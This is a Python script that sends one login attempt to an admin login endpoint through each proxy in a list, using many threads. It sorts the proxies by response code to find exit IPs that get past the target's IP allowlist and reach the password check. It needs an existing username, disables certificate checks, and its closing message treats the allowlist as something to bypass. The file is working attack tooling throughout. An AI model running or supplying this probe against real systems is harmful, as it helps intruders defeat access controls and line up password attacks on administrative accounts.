#!/usr/bin/env python3
"""Allowlist egress discovery probe.

Classifies proxy exits by the login endpoint's response code, so exits that
pass an IP allowlist (and therefore reach the password layer) can be found.

One request per exit. Nothing is written to the target beyond a single
login attempt per proxy.

Usage:
  python3 allowlist_egress_probe.py \
    --url https://target/admin/auth/login \
    --username admin \
    --proxies proxies.txt \
    --blocked-code 10014 \
    --allowed-code 10002

Proxy file: one per line, 'host:port' or 'scheme://host:port'.
"""
import argparse
import concurrent.futures as cf
import json
import sys


def load_proxies(path):
    out = []
    with open(path, encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if "://" not in line:
                line = "http://" + line
            out.append(line)
    seen, uniq = set(), []
    for p in out:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    return uniq


def probe(proxy, url, body, timeout):
    import requests
    requests.packages.urllib3.disable_warnings()
    try:
        r = requests.post(
            url,
            json=body,
            proxies={"http": proxy, "https": proxy},
            timeout=timeout,
            verify=False,
        )
    except Exception as exc:  # transport failure is the common case
        return proxy, "ERR", type(exc).__name__
    try:
        j = r.json()
    except Exception:
        return proxy, "NONJSON", r.text[:80].replace("\n", " ")
    code = j.get("code", j.get("status"))
    msg = j.get("message") or j.get("msg") or ""
    return proxy, code, str(msg)[:60]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", required=True, help="login endpoint")
    ap.add_argument("--username", required=True, help="a username confirmed to exist")
    ap.add_argument("--password", default="x")
    ap.add_argument(
        "--body-json",
        default='{"username":"{user}","password":"{pwd}"}',
        help="request body template; {user} and {pwd} are substituted",
    )
    ap.add_argument("--proxies", required=True)
    ap.add_argument("--blocked-code", default=None, help="response code meaning IP not allowed")
    ap.add_argument(
        "--allowed-code",
        default=None,
        help="response code meaning IP allowed (password evaluated)",
    )
    ap.add_argument("--workers", type=int, default=60)
    ap.add_argument("--timeout", type=int, default=12)
    ap.add_argument("--out", default="egress_probe.json")
    a = ap.parse_args()

    body = json.loads(
        a.body_json.replace("{user}", a.username).replace("{pwd}", a.password)
    )
    proxies = load_proxies(a.proxies)
    if not proxies:
        print("no proxies loaded", file=sys.stderr)
        raise SystemExit(1)
    print(f"proxies: {len(proxies)}", flush=True)

    counts = {}
    hits = []
    neutral = {"ERR", "NONJSON", "429", "430", "None"}

    with cf.ThreadPoolExecutor(max_workers=a.workers) as ex:
        futs = [ex.submit(probe, p, a.url, body, a.timeout) for p in proxies]
        for i, fut in enumerate(cf.as_completed(futs), 1):
            proxy, code, msg = fut.result()
            key = str(code)
            counts[key] = counts.get(key, 0) + 1

            if a.allowed_code is not None and key == str(a.allowed_code):
                print(f"HIT  {proxy} -> {key} {msg}", flush=True)
                hits.append({"proxy": proxy, "code": code, "msg": msg})
            elif (
                a.blocked_code is not None
                and key != str(a.blocked_code)
                and key not in neutral
            ):
                print(f"?    {proxy} -> {key} {msg}", flush=True)

            if i % 250 == 0:
                print(f"... {i}/{len(proxies)} {counts}", flush=True)

    print("counts:", counts)
    print(f"hits: {len(hits)}")
    for h in hits:
        print("  ", h)
    with open(a.out, "w", encoding="utf-8") as fh:
        json.dump({"counts": counts, "hits": hits}, fh, ensure_ascii=False, indent=1)
    print(f"written: {a.out}")

    if not hits:
        print(
            "NO HIT. Before concluding the allowlist is unbypassable, check: "
            "(1) the username actually exists - otherwise the IP check never ran; "
            "(2) you are not already 429/430; (3) proxies actually reached the "
            "target (a high ERR/NONJSON share means they did not).",
            file=sys.stderr,
        )


if __name__ == "__main__":
    main()
